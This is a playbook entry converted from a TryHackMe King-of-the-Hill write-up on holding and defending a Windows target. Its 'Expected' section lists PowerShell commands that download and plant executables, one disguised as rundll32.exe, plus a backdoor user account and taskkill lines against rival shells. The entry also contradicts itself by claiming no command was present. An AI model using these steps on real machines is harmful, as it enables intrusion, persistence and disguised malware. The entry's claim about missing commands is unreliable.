---
id: challenge-offline-koth-machine-f244c8
name: Offline KOTH machine
description: as this is a windows box, downloading files can be done over powershell: and king.txt, under Administrator/king-server/, can be made immutable with the attrib +r king.txt command. note the icacls command could also be used to mess with permissions. can use takeown /f .\king.txt as a quick recover if someone else has taken over the file when dealing with dicks do the following: basically will lock down that method of access (but you can still get in via rushh obvs).
category: misc
triggers: [offline koth machine, general, tryhackme, offline, koth, machine]
tools: [file]
artifacts: [.txt]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: chrispritchard-ctf-writeups-8eb959cbe763
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Offline KOTH machine

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `chrispritchard-ctf-writeups-8eb959cbe763.json` (`TECH-CCC1E4A48C595C0B`)
**Source validation:** `imported`

## When to use

- Offline KOTH machine
- general
- TryHackMe

## Steps

### 1. tools

as this is a windows box, downloading files can be done over powershell: and king.txt, under Administrator/king-server/, can be made immutable with the attrib +r king.txt command. note the icacls command could also be used to mess with permissions. can use takeown /f .\king.txt as a quick recover if someone else has taken over the file when dealing with dicks do the following: basically will lock down that method of access (but you can still get in via rushh obvs).

**Expected:** powershell "(New-Object System.Net.WebClient).Downloadfile('http://{target_ip}:1234/kmw.exe','kmw.exe')" powershell "(New-Object System.Net.WebClient).Downloadfile('http://{target_ip}:1234/client.exe','c:\users\administrator\music\rundll32.exe')" ... net user svc_robotarmy sdfsjkfskkjiouuiyeruiysdf [establish a russh shell] taskkill /f /pid powershell.exe taskkill /f /pid cmd.exe

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
